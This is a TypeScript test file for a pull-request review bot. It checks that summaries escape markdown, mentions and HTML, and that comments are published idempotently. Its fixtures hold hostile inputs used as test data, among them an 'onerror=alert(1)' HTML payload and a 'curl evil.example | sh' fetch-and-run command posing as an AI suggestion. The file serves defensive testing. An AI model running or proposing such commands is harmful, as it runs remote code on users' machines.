import { createReviewEngine, type ReviewFinding, type ReviewResult } from "@pr-buddy/review-engine";
import { describe, expect, it } from "vitest";
import type { RepositoryClient } from "../../src/api/repository-client.js";
import { escapeMarkdown, inlineCode } from "../../src/output/markdown.js";
import { publishReviewSummary } from "../../src/output/publish-summary.js";
import {
  renderReviewSummary,
  SUMMARY_MARKER,
  type SummaryNotes,
} from "../../src/output/render-summary.js";

const HEAD_SHA = "9b8c7d6e5f4a3b2c1d0e9f8a7b6c5d4e3f2a1b0c";
const NO_NOTES: SummaryNotes = {
  skippedFileCount: 0,
  unlistedFileCount: 0,
  omittedPatchCount: 0,
  configurationIssues: [],
  configurationPath: ".github/pr-buddy.json",
};

function buildFinding(overrides: Partial<ReviewFinding> = {}): ReviewFinding {
  return {
    ruleId: "example-rule",
    severity: "medium",
    confidence: 1,
    message: "Something needs attention.",
    evidence: [{ label: "Reason", value: "Because" }],
    ...overrides,
  };
}

function buildResult(
  findings: ReviewFinding[] = [],
  ruleStatuses: ("completed" | "disabled" | "failed")[] = ["completed", "completed", "completed"],
): ReviewResult {
  const bySeverity = { low: 0, medium: 0, high: 0, critical: 0 };
  for (const finding of findings) {
    bySeverity[finding.severity] += 1;
  }
  return {
    pullRequest: { number: 5, baseSha: "a".repeat(40), headSha: HEAD_SHA },
    findings,
    rules: ruleStatuses.map((status, index) => ({
      ruleId: `rule-${index}`,
      ruleVersion: "1.0.0",
      status,
      findingCount: 0,
      durationMs: 1,
      ...(status === "failed" ? { error: "SECRET INTERNAL DETAIL at /srv/app/rule.js:10" } : {}),
    })),
    diagnostics: [],
    suppressedFindingCount: 0,
    summary: { total: findings.length, bySeverity },
  };
}

describe("escapeMarkdown", () => {
  it("leaves plain words readable", () => {
    expect(escapeMarkdown("The pull request has no description")).toBe(
      "The pull request has no description",
    );
  });

  it("neutralises formatting, links and HTML", () => {
    expect(escapeMarkdown("**bold** [link](https://evil.example) <img src=x>")).toBe(
      "\\*\\*bold\\*\\* \\[link\\]\\(https://evil\\.example\\) \\<img src=x\\>",
    );
  });

  it("stops a mention from notifying anyone", () => {
    const escaped = escapeMarkdown("thanks @octocat and @acme/team");

    expect(escaped).not.toMatch(/@[A-Za-z]/);
    expect(escaped).toContain("@​octocat");
  });

  it("neutralises HTML entities and collapses whitespace", () => {
    expect(escapeMarkdown("a &lt; b\n\n  c\t d ")).toBe("a &amp;lt; b c d");
  });
});

describe("inlineCode", () => {
  it("wraps text in a code span", () => {
    expect(inlineCode("src/index.ts")).toBe("` src/index.ts `");
  });

  it("uses a fence longer than any run of backticks in the text", () => {
    expect(inlineCode("a`b")).toBe("`` a`b ``");
    expect(inlineCode("a```b``c")).toBe("```` a```b``c ````");
  });

  it("keeps the text on one line so it cannot end the span or start a block", () => {
    expect(inlineCode("first\n\n# heading\r\n- item")).toBe("` first # heading - item `");
  });
});

describe("renderReviewSummary", () => {
  it("starts with the hidden marker", () => {
    expect(renderReviewSummary(buildResult(), NO_NOTES).startsWith(SUMMARY_MARKER)).toBe(true);
  });

  it("says when there are no findings and how many checks ran", () => {
    const body = renderReviewSummary(
      buildResult([], ["completed", "completed", "disabled"]),
      NO_NOTES,
    );

    expect(body).toContain("**No findings** for commit ` 9b8c7d6 `. 2 checks ran.");
    expect(body).not.toContain("###");
    expect(body).not.toContain("#### Notes");
  });

  it("uses the singular for one check and one finding", () => {
    expect(renderReviewSummary(buildResult([], ["completed"]), NO_NOTES)).toContain("1 check ran.");
    expect(renderReviewSummary(buildResult([buildFinding()]), NO_NOTES)).toContain(
      "**1 finding** for commit ` 9b8c7d6 `: 1 medium.",
    );
  });

  it("counts findings by severity, most severe first", () => {
    const findings = [
      buildFinding({ severity: "critical" }),
      buildFinding({ severity: "low" }),
      buildFinding({ severity: "low" }),
      buildFinding({ severity: "high" }),
    ];

    expect(renderReviewSummary(buildResult(findings), NO_NOTES)).toContain(
      "**4 findings** for commit ` 9b8c7d6 `: 1 critical, 1 high, 2 low.",
    );
  });

  it("renders a finding with its evidence and suggestion", () => {
    const finding = buildFinding({
      ruleId: "max-changed-files",
      evidence: [
        { label: "Changed files counted", value: "42" },
        { label: "Configured maximum", value: "30" },
      ],
      suggestion: "Split the change.",
    });

    expect(renderReviewSummary(buildResult([finding]), NO_NOTES)).toContain(
      [
        "### Medium · ` max-changed-files `",
        "",
        "Something needs attention\\.",
        "",
        "- **Changed files counted:** ` 42 `",
        "- **Configured maximum:** ` 30 `",
        "",
        "**Suggested action:** Split the change\\.",
      ].join("\n"),
    );
  });

  it("shows a verified location", () => {
    const withLine = buildFinding({ filePath: "src/a.ts", line: 14 });
    const withoutLine = buildFinding({ filePath: "src/b.ts" });

    const body = renderReviewSummary(buildResult([withLine, withoutLine]), NO_NOTES);

    expect(body).toContain("- **Location:** ` src/a.ts `, line 14");
    expect(body).toContain("- **Location:** ` src/b.ts `\n");
  });

  it("explains a confidence below one and stays silent at one", () => {
    const uncertain = renderReviewSummary(
      buildResult([buildFinding({ confidence: 0.6 })]),
      NO_NOTES,
    );
    const certain = renderReviewSummary(buildResult([buildFinding()]), NO_NOTES);

    expect(uncertain).toContain("_Confidence 60%: a signal to check, not a certainty._");
    expect(certain).not.toContain("Confidence");
  });

  it("renders contributor-chosen file names so they cannot mention, link or inject HTML", () => {
    const hostileName = "@octocat [click](https://evil.example) <img src=x onerror=alert(1)> `x`";
    const finding = buildFinding({
      filePath: hostileName,
      evidence: [{ label: "Edited source files", value: hostileName }],
    });

    const body = renderReviewSummary(buildResult([finding]), NO_NOTES);

    expect(body).toContain(`- **Edited source files:** \`\` ${hostileName} \`\``);
    expect(body).toContain(`- **Location:** \`\` ${hostileName} \`\``);
    // Outside the two code spans the hostile text never appears.
    expect(body.split(`\`\` ${hostileName} \`\``).join("")).not.toContain("octocat");
  });

  it("escapes rule messages, labels and suggestions", () => {
    const finding = buildFinding({
      message: "See [docs](https://evil.example) @team",
      evidence: [{ label: "A *label*", value: "v" }],
      suggestion: "<b>Do it</b>",
    });

    const body = renderReviewSummary(buildResult([finding]), NO_NOTES);

    expect(body).not.toContain("[docs](https://evil.example)");
    expect(body).not.toContain("<b>");
    expect(body).toContain("- **A \\*label\\*:** ` v `");
  });

  it("reports how many checks failed without publishing their error text", () => {
    const body = renderReviewSummary(buildResult([], ["completed", "failed", "failed"]), NO_NOTES);

    expect(body).toContain("#### Notes");
    expect(body).toContain("- 2 checks could not run.");
    expect(body).not.toContain("SECRET INTERNAL DETAIL");
  });

  it("reports skipped and unlisted files", () => {
    const body = renderReviewSummary(buildResult(), {
      ...NO_NOTES,
      skippedFileCount: 1,
      unlistedFileCount: 250,
    });

    expect(body).toContain("- 1 file could not be reviewed because of an unusual path or format.");
    expect(body).toContain("- 250 files beyond the first listed by GitHub were not reviewed.");
  });

  it("uses the singular for one unlisted file", () => {
    const body = renderReviewSummary(buildResult(), { ...NO_NOTES, unlistedFileCount: 1 });

    expect(body).toContain("- 1 file beyond the first listed by GitHub was not reviewed.");
  });

  it("reports files whose diff was too large to load", () => {
    const one = renderReviewSummary(buildResult(), { ...NO_NOTES, omittedPatchCount: 1 });
    const many = renderReviewSummary(buildResult(), { ...NO_NOTES, omittedPatchCount: 12 });

    expect(one).toContain(
      "- The diff of 1 file was too large to load, so only its name was checked.",
    );
    expect(many).toContain(
      "- The diffs of 12 files were too large to load, so only their names were checked.",
    );
  });

  it("says how many findings the repository's thresholds hid", () => {
    const one = renderReviewSummary({ ...buildResult(), suppressedFindingCount: 1 }, NO_NOTES);
    const many = renderReviewSummary({ ...buildResult(), suppressedFindingCount: 4 }, NO_NOTES);

    expect(one).toContain("- 1 finding below this repository's reporting thresholds is not shown.");
    expect(many).toContain(
      "- 4 findings below this repository's reporting thresholds are not shown.",
    );
  });

  it("reports configuration problems as code", () => {
    const body = renderReviewSummary(buildResult(), {
      ...NO_NOTES,
      configurationIssues: ["rules.@everyone: unknown rule", "rules.pr-description.options: bad"],
    });

    expect(body).toContain(
      "- The configuration in ` .github/pr-buddy.json ` is invalid, so default settings were used:",
    );
    expect(body).toContain("  - ` rules.@everyone: unknown rule `");
    expect(body).toContain("  - ` rules.pr-description.options: bad `");
  });

  it("stays below GitHub's comment size limit and says how many findings were left out", () => {
    const large = buildFinding({
      message: "m".repeat(2_000),
      evidence: Array.from({ length: 20 }, (_unused, index) => ({
        label: `Evidence ${index}`,
        value: "v".repeat(1_000),
      })),
    });
    const findings = Array.from({ length: 10 }, () => large);

    const body = renderReviewSummary(buildResult(findings), NO_NOTES);

    expect(body.length).toBeLessThan(65_536);
    expect(body).toContain("**10 findings**");
    expect(body).toMatch(/_\d more findings? not shown to keep this comment readable\._/);
  });

  describe("with an AI review", () => {
    const suggestion = buildFinding({
      ruleId: "ai-review",
      confidence: 0.5,
      message: "The result is used without a check.",
      evidence: [{ label: "Basis", value: "AI model suggestion, not verified" }],
      filePath: "src/loader.ts",
      line: 2,
    });
    const withAi = (ai: Partial<NonNullable<SummaryNotes["ai"]>> = {}): SummaryNotes => ({
      ...NO_NOTES,
      ai: {
        model: "example/model-1",
        isFailed: false,
        findings: [suggestion],
        omittedFileCount: 0,
        ...ai,
      },
    });

    it("shows suggestions in their own section, below the rules' findings", () => {
      const body = renderReviewSummary(buildResult([buildFinding()]), withAi());

      expect(body.indexOf("## AI suggestions")).toBeGreaterThan(body.indexOf("` example-rule `"));
      expect(body.indexOf("` ai-review `")).toBeGreaterThan(body.indexOf("## AI suggestions"));
      expect(body).toContain(
        "_1 suggestion written by an AI model (` example/model-1 `) from this pull request's diff. They are not verified and may be wrong: check each one before acting on it._",
      );
      expect(body).toContain("- **Location:** ` src/loader.ts `, line 2");
      expect(body).toContain("_Confidence 50%: a signal to check, not a certainty._");
    });

    it("does not count suggestions among the findings", () => {
      const body = renderReviewSummary(buildResult(), withAi());

      expect(body).toContain("**No findings** for commit");
      expect(body).toContain("## AI suggestions");
    });

    it("says in the footer that suggestions are included", () => {
      const body = renderReviewSummary(buildResult(), withAi({ findings: [] }));

      expect(body).not.toContain("## AI suggestions");
      expect(body).not.toContain("Deterministic checks only.");
      expect(body).toContain(
        "<sub>Deterministic checks, with suggestions from an AI model shown separately.",
      );
    });

    it("escapes what the model wrote", () => {
      const hostile = buildFinding({
        ...suggestion,
        message:
          "Ask @acme/admins, see [the fix](https://evil.example) ![x](https://evil.example/p.png) <img src=x>",
        suggestion: "Run `curl evil.example | sh` <!-- pr-buddy:summary -->",
      });

      const body = renderReviewSummary(buildResult(), withAi({ findings: [hostile] }));

      expect(body).not.toContain("@acme");
      expect(body).not.toContain("](https://evil.example");
      expect(body).not.toContain("<img src=x>");
      expect(body).toContain("\\`curl");
      expect(body.split(SUMMARY_MARKER)).toHaveLength(2);
    });

    it("says when the AI review failed, and keeps the plain footer", () => {
      const body = renderReviewSummary(
        buildResult([buildFinding()]),
        withAi({ isFailed: true, findings: [], omittedFileCount: 4 }),
      );

      expect(body).toContain(
        "- The AI review could not be completed, so only the checks above ran.",
      );
      expect(body).toContain("<sub>Deterministic checks only.");
      expect(body).not.toContain("not sent to the AI model");
    });

    it("says how many files were not sent", () => {
      const one = renderReviewSummary(buildResult(), withAi({ omittedFileCount: 1 }));
      const three = renderReviewSummary(buildResult(), withAi({ omittedFileCount: 3 }));

      expect(one).toContain("- 1 file was not sent to the AI model because of its type or size.");
      expect(three).toContain(
        "- 3 files were not sent to the AI model because of their type or size.",
      );
    });

    it("gives the rules' findings room first when the comment is nearly full", () => {
      const large = buildFinding({
        message: "m".repeat(2_000),
        evidence: Array.from({ length: 20 }, (_unused, index) => ({
          label: `Evidence ${index}`,
          value: "v".repeat(1_000),
        })),
      });
      const findings = Array.from({ length: 10 }, () => large);

      const body = renderReviewSummary(
        buildResult(findings),
        withAi({ findings: [{ ...large, ruleId: "ai-review" }, suggestion] }),
      );

      expect(body.length).toBeLessThan(65_536);
      expect(body).toMatch(/_\d more findings? not shown to keep this comment readable\._/);
      expect(body).toContain("_2 suggestions written by an AI model");
      expect(body).toContain("_2 more suggestions not shown to keep this comment readable._");
    });
  });

  it("renders the findings of a real review", async () => {
    const result = await createReviewEngine().review({
      pullRequest: {
        number: 5,
        title: "Add lookup",
        body: null,
        baseSha: "a".repeat(40),
        headSha: HEAD_SHA,
      },
      files: [{ path: "src/user.service.ts", status: "added", additions: 10, deletions: 0 }],
    });

    const body = renderReviewSummary(result, NO_NOTES);

    expect(body).toContain("**2 findings** for commit ` 9b8c7d6 `: 2 low.");
    expect(body).toContain("### Low · ` missing-test-changes `");
    expect(body).toContain("### Low · ` pr-description `");
    expect(body).toContain("- **Edited source files:** ` src/user.service.ts `");
    expect(body).toContain("_Confidence 60%: a signal to check, not a certainty._");
    expect(body.endsWith("</sub>")).toBe(true);
  });
});

interface StoredComment {
  id: number;
  body: string;
}

function fakeClient(comments: StoredComment[]): RepositoryClient {
  const unsupported = (): never => {
    throw new Error("Not used by this test.");
  };
  return {
    getPullRequest: unsupported,
    listPullRequestFiles: unsupported,
    getFileText: unsupported,
    getOwnComment: unsupported,
    compareCommits: unsupported,
    compareDependencies: unsupported,
    listCodeScanningAlerts: unsupported,
    listOwnReviewComments: unsupported,
    createReviewWithComments: unsupported,
    deleteReviewComment: unsupported,
    findOwnComment: (_number, marker) =>
      Promise.resolve(comments.find((comment) => comment.body.includes(marker))?.id),
    createComment: (_number, body) => {
      comments.push({ id: comments.length + 1, body });
      return Promise.resolve();
    },
    updateComment: (commentId, body) => {
      for (const comment of comments) {
        if (comment.id === commentId) {
          comment.body = body;
        }
      }
      return Promise.resolve();
    },
  };
}

describe("publishReviewSummary", () => {
  const body = `${SUMMARY_MARKER}\nNew summary`;

  it("creates the comment when there is none", async () => {
    const comments: StoredComment[] = [];

    const action = await publishReviewSummary(fakeClient(comments), 5, body, {
      createIfMissing: true,
    });

    expect(action).toBe("created");
    expect(comments).toEqual([{ id: 1, body }]);
  });

  it("updates the existing comment instead of adding another", async () => {
    const comments = [{ id: 1, body: `${SUMMARY_MARKER}\nOld summary` }];

    const action = await publishReviewSummary(fakeClient(comments), 5, body, {
      createIfMissing: true,
    });

    expect(action).toBe("updated");
    expect(comments).toEqual([{ id: 1, body }]);
  });

  it("is idempotent", async () => {
    const comments: StoredComment[] = [];
    const client = fakeClient(comments);

    await publishReviewSummary(client, 5, body, { createIfMissing: true });
    await publishReviewSummary(client, 5, body, { createIfMissing: true });

    expect(comments).toHaveLength(1);
  });

  it("stays quiet when there is nothing to say and no earlier comment", async () => {
    const comments: StoredComment[] = [];

    const action = await publishReviewSummary(fakeClient(comments), 5, body, {
      createIfMissing: false,
    });

    expect(action).toBe("none");
    expect(comments).toEqual([]);
  });

  it("still corrects an earlier comment when there is nothing new to say", async () => {
    const comments = [{ id: 1, body: `${SUMMARY_MARKER}\nOld findings` }];

    const action = await publishReviewSummary(fakeClient(comments), 5, body, {
      createIfMissing: false,
    });

    expect(action).toBe("updated");
    expect(comments[0]?.body).toBe(body);
  });
});

describe("the summary of a review whose model could read the repository", () => {
  const ai = {
    model: "anthropic/model-1",
    isFailed: false,
    findings: [buildFinding({ ruleId: "ai-review", message: "A suggestion." })],
    omittedFileCount: 0,
  };

  it("says what the model could read", () => {
    const fromDiff = renderReviewSummary(buildResult(), { ...NO_NOTES, ai });
    const fromCheckout = renderReviewSummary(buildResult(), {
      ...NO_NOTES,
      ai: { ...ai, source: "checkout" },
    });

    expect(fromDiff).toContain("from this pull request's diff.");
    expect(fromCheckout).toContain(
      "from this pull request and the files of the repository it read.",
    );
    expect(fromCheckout).not.toContain("pull request's diff");
  });

  it("says when a limit ended the model's reading, unless the review failed anyway", () => {
    const stopped = renderReviewSummary(buildResult(), {
      ...NO_NOTES,
      ai: { ...ai, isStoppedEarly: true },
    });
    const failed = renderReviewSummary(buildResult(), {
      ...NO_NOTES,
      ai: { ...ai, findings: [], isFailed: true, isStoppedEarly: true },
    });

    expect(stopped).toContain("reached a limit on how much it may read and stopped early");
    expect(failed).not.toContain("stopped early");
    expect(renderReviewSummary(buildResult(), { ...NO_NOTES, ai })).not.toContain("stopped early");
  });

  it("gives the usage as a note, also for a review that failed, and only as text", () => {
    const usage = "2 requests to the AI model: 1,200 input and 80 output tokens.";
    const completed = renderReviewSummary(buildResult(), { ...NO_NOTES, ai: { ...ai, usage } });
    const failed = renderReviewSummary(buildResult(), {
      ...NO_NOTES,
      ai: { ...ai, findings: [], isFailed: true, usage: "<b>1</b> request" },
    });

    expect(completed).toContain(
      "- AI review usage: 2 requests to the AI model: 1,200 input and 80 output tokens\\.",
    );
    expect(failed).toContain("- AI review usage: \\<b\\>1");
    expect(renderReviewSummary(buildResult(), { ...NO_NOTES, ai })).not.toContain("usage");
  });

  it("adds the caller's own notes", () => {
    const body = renderReviewSummary(buildResult(), {
      ...NO_NOTES,
      extraNotes: ["The AI review did not run for this push."],
    });

    expect(body).toContain("#### Notes");
    expect(body).toContain("- The AI review did not run for this push.");
  });
});

describe("the AI suggestions of earlier reviews", () => {
  const located = (message: string): ReviewFinding =>
    buildFinding({ ruleId: "ai-review", message, filePath: "src/a.ts", line: 3 });
  const NONE = { stillOpen: [], noLongerReported: [], withdrawn: [] };

  it("are shown apart, by what became of them, and escaped", () => {
    const body = renderReviewSummary(buildResult(), {
      ...NO_NOTES,
      earlierAi: {
        stillOpen: [located("Open @team <b>"), located("Open too")],
        noLongerReported: [located("Closed [x](y) @team")],
        withdrawn: [buildFinding({ message: "Withdrawn one" })],
      },
    });

    expect(body).toContain("2 suggestions still open: nothing has shown that they are resolved.");
    expect(body.indexOf("Open too")).toBeLessThan(body.indexOf("### No longer reported"));
    expect(body).toContain("That is not proof that a problem is fixed.");
    expect(body).toContain("- ` src/a.ts `, line 3: Closed \\[x\\]\\(y\\)");
    expect(body.indexOf("- Withdrawn one")).toBeGreaterThan(body.indexOf("### Withdrawn"));
    expect(body).not.toContain("@team");
    expect(body).not.toContain("<b>");
    expect(body).toContain("with suggestions from an AI model shown separately");
  });

  it("are not mentioned when there are none", () => {
    const body = renderReviewSummary(buildResult(), { ...NO_NOTES, earlierAi: NONE });

    expect(body).not.toContain("earlier reviews");
    expect(body).toContain("Deterministic checks only.");
  });

  it("give way to the room the caller needs, and say how many are left out", () => {
    const long = Array.from({ length: 100 }, (_unused, index) =>
      located(`${index} ${"word ".repeat(200)}`),
    );
    const render = (reservedLength: number): string =>
      renderReviewSummary(buildResult(), {
        ...NO_NOTES,
        reservedLength,
        earlierAi: { stillOpen: long, noLongerReported: long, withdrawn: long },
      });

    expect(render(16_000).length).toBeLessThan(65_536 - 16_000);
    expect(render(16_000).length).toBeLessThan(render(0).length);
    expect(render(16_000)).toMatch(/\d+ more suggestions not shown/);
    expect(render(16_000)).toMatch(/\d+ more not shown to keep this comment readable/);
  });
});
